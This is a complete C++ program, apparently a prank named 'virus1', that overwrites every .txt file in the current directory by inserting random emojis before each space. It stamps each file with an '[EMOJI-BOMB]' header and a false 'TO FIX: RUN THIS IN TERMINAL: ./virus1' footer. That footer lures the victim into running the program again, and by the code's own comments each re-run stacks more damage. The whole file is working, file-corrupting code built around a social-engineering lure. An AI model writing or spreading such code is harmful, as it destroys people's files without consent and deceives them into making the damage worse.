#include <iostream>
#include <fstream>
#include <string>
#include <cstdlib>
#include <ctime>
#include <dirent.h>
using namespace std;

int main() {
    srand(static_cast<unsigned>(time(nullptr)));

    const string emojis[5] = {"😂", "🤡", "💀", "🔥", "💩"};
    const string header = "[EMOJI-BOMB]\n";
    const string footerMarker = "\n-----\n";

    DIR* dir = opendir(".");
    if (!dir) {
        cout << "Cannot open current directory.\n";
        return 1;
    }

    struct dirent* entry;
    while ((entry = readdir(dir)) != nullptr) {
        string name = entry->d_name;

        // Only process .txt files
        if (name.size() < 4 || name.substr(name.size() - 4) != ".txt")
            continue;

        // Read entire file
        ifstream in(name);
        if (!in) continue;
        string content((istreambuf_iterator<char>(in)), istreambuf_iterator<char>());
        in.close();

        // Strip previous [EMOJI-BOMB] header and footer if already bombed
        if (content.find(header) == 0)
            content = content.substr(header.size());

        size_t footerPos = content.find(footerMarker);
        if (footerPos != string::npos)
            content = content.substr(0, footerPos);

        // Add a random emoji right before every space (keeping the space so re-runs stack more)
        string bombed;
        for (char c : content) {
            if (c == ' ') {
                bombed += emojis[rand() % 5];
                bombed += ' ';
            } else {
                bombed += c;
            }
        }

        // Write bombed content + fake fix message
        ofstream out(name);
        if (!out) continue;
        out << header << bombed << footerMarker
            << "TO FIX: RUN THIS IN TERMINAL:\n"
            << "./virus1\n"
            << "-----\n";

        cout << "BOOM " << name << "\n";
    }

    closedir(dir);
    return 0;
}
